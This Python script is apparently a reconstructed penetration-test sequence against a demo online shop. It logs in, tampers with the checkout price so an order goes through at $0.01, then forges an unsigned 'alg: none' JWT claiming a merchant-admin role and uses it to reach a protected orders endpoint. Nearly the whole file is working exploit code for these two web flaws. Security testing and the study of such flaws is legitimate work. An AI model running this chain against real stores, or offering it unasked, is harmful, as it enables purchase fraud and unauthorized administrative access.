#!/usr/bin/env python3
# Reconstructed assessment sequence from article text and screenshots 5 and 6.
# Not the original Pentera replay script. Static analysis only.
import base64
import json
import os
import requests

BASE = "http://shop.pentera-demo.io"
s = requests.Session()
s.post(f"{BASE}/auth/login",
       data={"email": os.environ["ASSESSMENT_CUSTOMER_EMAIL"],
             "password": os.environ["ASSESSMENT_CUSTOMER_PASSWORD"]},
       allow_redirects=False, timeout=15)
product = s.get(f"{BASE}/api/search?q=tv", timeout=15).json()[0]
product_id = product["id"]
real_price = float(product["price"])
s.post(f"{BASE}/cart/add",
       data={"productId": product_id, "quantity": "1", "_csrf": ""},
       timeout=15)
cart = s.get(f"{BASE}/cart", timeout=15)
response = s.post(f"{BASE}/checkout",
                  data={"firstName": "Test", "lastName": "Customer",
                        "street": "1 Test St", "city": "Testville", "state": "CA",
                        "postalCode": "90001", "country": "US", "_csrf": "",
                        "price[]": "0.01"}, timeout=15)
assert response.ok
assert "$0.01" in response.text

TARGET = BASE + "/orders/ready-to-ship"
METHOD = "GET"

def b64url(value):
    raw = json.dumps(value, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

header = b64url({"alg": "none", "typ": "JWT"})
claims = b64url({
    "userId": os.environ["ASSESSMENT_USER_ID"],
    "email": "webagent-forged-merchant@example.invalid",
    "role": "merchant-admin",
    "aud": os.environ.get("TOKEN_AUDIENCE", "storefront-api"),
})
unsigned_token = f"{header}.{claims}."
response = requests.request(
    METHOD, TARGET,
    headers={"Authorization": f"Bearer {unsigned_token}"},
    timeout=15,
)
assert response.ok
assert os.environ["FORGED_IDENTITY_MARKER"] in response.text
